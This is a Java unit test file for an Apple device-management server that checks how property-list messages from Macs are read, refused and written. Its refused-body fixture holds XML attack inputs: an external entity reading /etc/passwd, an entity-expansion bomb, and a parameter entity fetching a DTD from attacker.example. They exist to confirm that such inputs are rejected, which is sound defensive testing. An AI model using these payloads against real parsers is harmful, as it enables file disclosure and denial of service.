package com.korur.oba.connect.apple.helper;

// 2. Third-party
import com.dd.plist.NSArray;
import com.dd.plist.NSData;
import com.dd.plist.NSDictionary;
import com.dd.plist.NSNumber;
import com.dd.plist.NSString;
import com.dd.plist.PropertyListParser;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.MethodSource;
import org.mockito.ArgumentCaptor;
import org.mockito.Mock;
import org.mockito.junit.jupiter.MockitoExtension;

import static org.assertj.core.api.Assertions.assertThat;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.atLeastOnce;
import static org.mockito.Mockito.verify;

// 3. Java SDK
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.UUID;

// 4. Internal
import com.korur.oba.connect.apple.constant.validator.AppleMdmRequestValidatorLogConstant;
import com.korur.oba.connect.apple.exception.ExceptionDomainAppleError;
import com.korur.oba.connect.apple.fixture.UlakMdmPlistTestData;
import com.korur.oba.connect.apple.properties.ApplePlatformSettings;
import com.korur.oba.connect.apple.service.AppleConnectionQueryService;
import com.korur.oba.connect.apple.validator.AppleMdmRequestValidator;
import com.korur.oba.dojo.exception.internal.business.BadRequestException;
import com.korur.oba.dojo.exception.internal.infrastructure.InternalServerErrorException;
import com.korur.oba.dojo.logging.enums.LogLayer;
import com.korur.oba.dojo.logging.enums.LogPrefix;
import com.korur.oba.dojo.logging.service.LoggingService;
import com.korur.oba.shrine.device.dto.DeviceCheckInMessage;
import com.korur.oba.shrine.device.dto.DeviceCommandDelivery;
import com.korur.oba.shrine.device.dto.DeviceConnectMessage;
import com.korur.oba.shrine.device.enums.DeviceCommandRequestType;
import com.korur.oba.shrine.device.enums.DeviceConnectStatus;
import com.korur.oba.shrine.device.enums.DeviceCheckInMessageType;

/**
 * Unit tests of reading a Mac's property list message.
 *
 * @docType TEST
 * @author Merthan Tukus
 * @since 2026-12-20
 * @updated 2026-12-20
 */
@ExtendWith(MockitoExtension.class)
@DisplayName("Reading a Mac's property list message")
class AppleMdmPlistHelperUnitTest {

    private static final String SECRET_MARKER = "secret-marker-7f3a";
    private static final String PLIST_START = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n";
    private static final String APPLE_DOCTYPE = "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            + "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n";

    @Mock
    private AppleConnectionQueryService appleConnectionQueryService;

    @Mock
    private LoggingService loggingService;

    private AppleMdmPlistHelper helper;

    @BeforeEach
    void setUp() {
        AppleMdmRequestValidator validator = new AppleMdmRequestValidator(
                new ApplePlatformSettings(null, null, URI.create("https://mdm.example.com")),
                appleConnectionQueryService, loggingService);
        helper = new AppleMdmPlistHelper(validator, loggingService);
    }

    /** Bodies that must be refused, each with the check it fails. */
    static List<Arguments> refusedBodies() {
        String entityBody = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY secret SYSTEM \"file:///etc/passwd\">]>\n"
                + "<plist version=\"1.0\"><dict><key>MessageType</key><string>&secret;</string></dict></plist>";
        String billionLaughs = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY a \"aaaaaaaaaa\"><!ENTITY b \"&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;\">]>\n"
                + "<plist version=\"1.0\"><dict><key>MessageType</key><string>&b;</string></dict></plist>";
        String parameterEntity = PLIST_START
                + "<!DOCTYPE plist [<!ENTITY % remote SYSTEM \"http://attacker.example/x.dtd\"> %remote;]>\n"
                + "<plist version=\"1.0\"><dict/></plist>";
        StringBuilder deep = new StringBuilder(PLIST_START + "<plist version=\"1.0\"><dict><key>k</key>");
        for (int level = 0; level < 40; level++) {
            deep.append("<array>");
        }
        for (int level = 0; level < 40; level++) {
            deep.append("</array>");
        }
        deep.append("</dict></plist>");
        return List.of(
                Arguments.of("binary plist", "bplist00" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_BINARY_PLIST),
                Arguments.of("not XML", "MessageType=" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_MALFORMED_XML),
                Arguments.of("unclosed element", PLIST_START + "<plist><dict><key>" + SECRET_MARKER,
                        AppleMdmRequestValidatorLogConstant.REASON_MALFORMED_XML),
                Arguments.of("external entity", entityBody,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("entity expansion", billionLaughs,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("external parameter entity", parameterEntity,
                        AppleMdmRequestValidatorLogConstant.REASON_ENTITY_DECLARATIONS),
                Arguments.of("too deep", deep.toString(), AppleMdmRequestValidatorLogConstant.REASON_TOO_DEEP),
                Arguments.of("array at the top", PLIST_START + APPLE_DOCTYPE
                        + "<plist version=\"1.0\"><array><string>" + SECRET_MARKER + "</string></array></plist>",
                        AppleMdmRequestValidatorLogConstant.REASON_NOT_A_DICTIONARY),
                Arguments.of("integer that is not a number", PLIST_START + "<plist version=\"1.0\"><dict><key>k</key>"
                        + "<integer>" + SECRET_MARKER + "</integer></dict></plist>",
                        AppleMdmRequestValidatorLogConstant.REASON_NOT_A_DICTIONARY));
    }

    @Nested
    @DisplayName("readMessage")
    class ReadMessage {

        @Test
        @DisplayName("A message as a Mac writes it, with Apple's document type line, is read as a dictionary")
        void appleMessage_returnsDictionary() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("Authenticate",
                    "SerialNumber", "C02TEST", "UDID", "0000-1111"));

            // Act
            NSDictionary message = helper.readMessage(body);

            // Assert
            assertEquals(new NSString("Authenticate"), message.objectForKey("MessageType"));
            assertEquals(new NSString("C02TEST"), message.objectForKey("SerialNumber"));
            assertThat(new String(body, StandardCharsets.UTF_8)).contains("<!DOCTYPE plist PUBLIC");
        }

        @Test
        @DisplayName("A message without a document type line is read too")
        void messageWithoutDoctype_returnsDictionary() {
            // Arrange
            byte[] body = (PLIST_START + "<plist version=\"1.0\"><dict><key>MessageType</key>"
                    + "<string>CheckOut</string></dict></plist>").getBytes(StandardCharsets.UTF_8);

            // Act
            NSDictionary message = helper.readMessage(body);

            // Assert
            assertEquals(new NSString("CheckOut"), message.objectForKey("MessageType"));
        }

        @ParameterizedTest(name = "{0}")
        @MethodSource("com.korur.oba.connect.apple.helper.AppleMdmPlistHelperUnitTest#refusedBodies")
        @DisplayName("A body that fails a reading check is refused with 400, and the log names the check, never the body")
        void refusedBody_throwsBadRequestWithoutLoggingBody(String scenario, String body, String reason) {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readMessage(body.getBytes(StandardCharsets.UTF_8)), scenario);

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
            verify(loggingService).info(any(LogPrefix.class), eq(LogLayer.VALIDATOR),
                    eq(AppleMdmRequestValidatorLogConstant.MESSAGE_REFUSED), eq(reason));
            ArgumentCaptor<Object> logArguments = ArgumentCaptor.forClass(Object.class);
            verify(loggingService, atLeastOnce()).info(any(LogPrefix.class), any(LogLayer.class), anyString(),
                    logArguments.capture());
            List<Object> logged = logArguments.getAllValues();
            assertThat(logged.toString()).doesNotContain(SECRET_MARKER).doesNotContain("passwd");
        }
    }

    /** Check-in messages that must be refused, each with the check it fails. */
    static List<Arguments> refusedCheckIns() {
        return List.of(
                Arguments.of(UlakMdmPlistTestData.message("DeclarativeManagement"),
                        AppleMdmRequestValidatorLogConstant.REASON_UNSUPPORTED_TYPE),
                Arguments.of(UlakMdmPlistTestData.message("Authenticate", "Topic", "topic", "SerialNumber", "C02"),
                        AppleMdmRequestValidatorLogConstant.REASON_MISSING_KEY),
                Arguments.of(UlakMdmPlistTestData.message("TokenUpdate", "Topic", "topic", "PushMagic", "magic"),
                        AppleMdmRequestValidatorLogConstant.REASON_MISSING_KEY),
                Arguments.of(UlakMdmPlistTestData.message("TokenUpdate", "Topic", "topic", "PushMagic", "magic",
                        "Token", "not-data"), AppleMdmRequestValidatorLogConstant.REASON_BAD_VALUE),
                Arguments.of(UlakMdmPlistTestData.message("Authenticate", "Topic", "topic", "SerialNumber",
                        "C".repeat(65), "UDID", "udid"), AppleMdmRequestValidatorLogConstant.REASON_BAD_VALUE));
    }

    @Nested
    @DisplayName("readCheckIn")
    class ReadCheckIn {

        @Test
        @DisplayName("A TokenUpdate is read with its token as lowercase hex and a user key flagged")
        void tokenUpdate_returnsMessage() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("TokenUpdate", "Topic", "topic",
                    "Token", new NSData(new byte[] {(byte) 0xAB, 0x01}), "PushMagic", "magic",
                    "AwaitingConfiguration", new NSNumber(true), "UserShortName", "ada"));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals(DeviceCheckInMessageType.TOKEN_UPDATE, message.messageType());
            assertEquals("ab01", message.pushToken());
            assertEquals("magic", message.pushMagic());
            assertTrue(message.awaitingConfiguration());
            assertTrue(message.userChannel());
        }

        @Test
        @DisplayName("An Authenticate is read with what the Mac reports about itself")
        void authenticate_returnsMessage() {
            // Arrange
            byte[] body = UlakMdmPlistTestData.body(UlakMdmPlistTestData.message("Authenticate", "Topic", "topic",
                    "SerialNumber", "C02TEST", "UDID", "udid", "OSVersion", "15.2", "DeviceName", "Mac"));

            // Act
            DeviceCheckInMessage message = helper.readCheckIn(body);

            // Assert
            assertEquals(DeviceCheckInMessageType.AUTHENTICATE, message.messageType());
            assertEquals("C02TEST", message.serialNumber());
            assertEquals("15.2", message.osVersion());
            assertFalse(message.userChannel());
        }

        @ParameterizedTest(name = "{1}")
        @MethodSource("com.korur.oba.connect.apple.helper.AppleMdmPlistHelperUnitTest#refusedCheckIns")
        @DisplayName("A message Ulak does not handle, or with a missing or bad value, is refused with 400")
        void refusedCheckIn_throwsBadRequest(NSDictionary message, String reason) {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readCheckIn(UlakMdmPlistTestData.body(message)));

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
            verify(loggingService).info(any(LogPrefix.class), eq(LogLayer.VALIDATOR),
                    eq(AppleMdmRequestValidatorLogConstant.MESSAGE_REFUSED), eq(reason));
        }
    }

    /** A connect message with the given Status and key and value pairs after it. */
    private static byte[] connectBody(String status, Object... keysAndValues) {
        NSDictionary message = new NSDictionary();
        message.put("Status", status);
        message.put("UDID", "udid-of-the-test-mac");
        // Keys and values come in pairs; an odd count is a mistake in the test, named here instead of as an index error.
        if (keysAndValues.length % 2 != 0) {
            throw new IllegalArgumentException("Keys and values must come in pairs, got " + keysAndValues.length);
        }
        for (int index = 0; index < keysAndValues.length; index += 2) {
            message.put((String) keysAndValues[index], keysAndValues[index + 1]);
        }
        return UlakMdmPlistTestData.body(message);
    }

    /** An ErrorChain of one entry, as a Mac reports a failed command. */
    private static NSArray errorChain() {
        NSDictionary entry = new NSDictionary();
        entry.put("ErrorCode", 12021);
        entry.put("ErrorDomain", "MCMDMErrorDomain");
        entry.put("USEnglishDescription", "The command could not be run.");
        NSArray chain = new NSArray(1);
        chain.setValue(0, entry);
        return chain;
    }

    @Nested
    @DisplayName("readConnect")
    class ReadConnect {

        @Test
        @DisplayName("An Idle is read without a command or result")
        void idle_returnsMessageWithoutCommand() {
            // Act
            DeviceConnectMessage message = helper.readConnect(connectBody("Idle"));

            // Assert
            assertEquals(DeviceConnectStatus.IDLE, message.status());
            assertNull(message.commandUuid());
            assertNull(message.resultPlist());
        }

        @Test
        @DisplayName("An Acknowledged keeps the whole body as its result")
        void acknowledged_keepsBodyAsResult() {
            // Arrange
            UUID commandUuid = UUID.randomUUID();
            byte[] body = connectBody("Acknowledged", "CommandUUID", commandUuid.toString(), "QueryResponses",
                    new NSDictionary());

            // Act
            DeviceConnectMessage message = helper.readConnect(body);

            // Assert
            assertEquals(DeviceConnectStatus.ACKNOWLEDGED, message.status());
            assertEquals(commandUuid, message.commandUuid());
            assertEquals(new String(body, StandardCharsets.UTF_8), message.resultPlist());
        }

        @Test
        @DisplayName("An Error keeps its ErrorChain and no result")
        void error_keepsErrorChain() {
            // Arrange
            byte[] body = connectBody("Error", "CommandUUID", UUID.randomUUID().toString(), "ErrorChain",
                    errorChain());

            // Act
            DeviceConnectMessage message = helper.readConnect(body);

            // Assert
            assertEquals(DeviceConnectStatus.ERROR, message.status());
            assertThat(message.errorChain()).contains("MCMDMErrorDomain");
            assertNull(message.resultPlist());
        }

        @Test
        @DisplayName("A CommandUUID that is no UUID names no command and is passed on as null")
        void commandUuidNotUuid_returnsNullCommand() {
            // Act
            DeviceConnectMessage message = helper.readConnect(connectBody("NotNow", "CommandUUID", "not-a-uuid"));

            // Assert
            assertEquals(DeviceConnectStatus.NOT_NOW, message.status());
            assertNull(message.commandUuid());
        }

        @Test
        @DisplayName("A status Ulak does not handle is refused with 400")
        void unknownStatus_throwsBadRequest() {
            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class,
                    () -> helper.readConnect(connectBody("Unknown")));

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
        }

        @Test
        @DisplayName("An ErrorChain that is no array is refused with 400")
        void errorChainNotArray_throwsBadRequest() {
            // Arrange
            byte[] body = connectBody("Error", "CommandUUID", UUID.randomUUID().toString(), "ErrorChain", "text");

            // Act
            BadRequestException refusal = assertThrows(BadRequestException.class, () -> helper.readConnect(body));

            // Assert
            assertEquals(ExceptionDomainAppleError.API_APPLE_MDM_MESSAGE_UNREADABLE.getCode(), refusal.getErrorCode());
        }
    }

    @Nested
    @DisplayName("writeCommand")
    class WriteCommand {

        @Test
        @DisplayName("The command is the CommandUUID beside the stored Command dictionary")
        void storedCommand_wrapsWithCommandUuid() throws Exception {
            // Arrange
            UUID commandUuid = UUID.randomUUID();
            NSDictionary command = new NSDictionary();
            command.put("RequestType", "DeviceInformation");
            DeviceCommandDelivery delivery = new DeviceCommandDelivery(commandUuid,
                    DeviceCommandRequestType.DEVICE_INFORMATION, command.toXMLPropertyList());

            // Act
            byte[] body = helper.writeCommand(delivery);

            // Assert
            NSDictionary written = (NSDictionary) PropertyListParser.parse(body);
            assertEquals(commandUuid.toString(), written.objectForKey("CommandUUID").toJavaObject());
            NSDictionary writtenCommand = (NSDictionary) written.objectForKey("Command");
            assertEquals("DeviceInformation", writtenCommand.objectForKey("RequestType").toJavaObject());
        }

        @Test
        @DisplayName("A stored payload that is no dictionary fails with 500 without logging it")
        void unreadablePayload_throwsInternalServerError() {
            // Arrange
            DeviceCommandDelivery delivery = new DeviceCommandDelivery(UUID.randomUUID(),
                    DeviceCommandRequestType.DEVICE_LOCK, "not a plist " + SECRET_MARKER);

            // Act
            assertThrows(InternalServerErrorException.class, () -> helper.writeCommand(delivery));

            // Assert
            verify(loggingService).error(any(LogPrefix.class), eq(LogLayer.VALIDATOR),
                    eq(AppleMdmRequestValidatorLogConstant.STORED_COMMAND_UNREADABLE), eq(delivery.commandUuid()),
                    eq(DeviceCommandRequestType.DEVICE_LOCK));
            ArgumentCaptor<Object> logArguments = ArgumentCaptor.forClass(Object.class);
            verify(loggingService, atLeastOnce()).info(any(LogPrefix.class), any(LogLayer.class), anyString(),
                    logArguments.capture());
            assertThat(logArguments.getAllValues().toString()).doesNotContain(SECRET_MARKER);
        }
    }
}
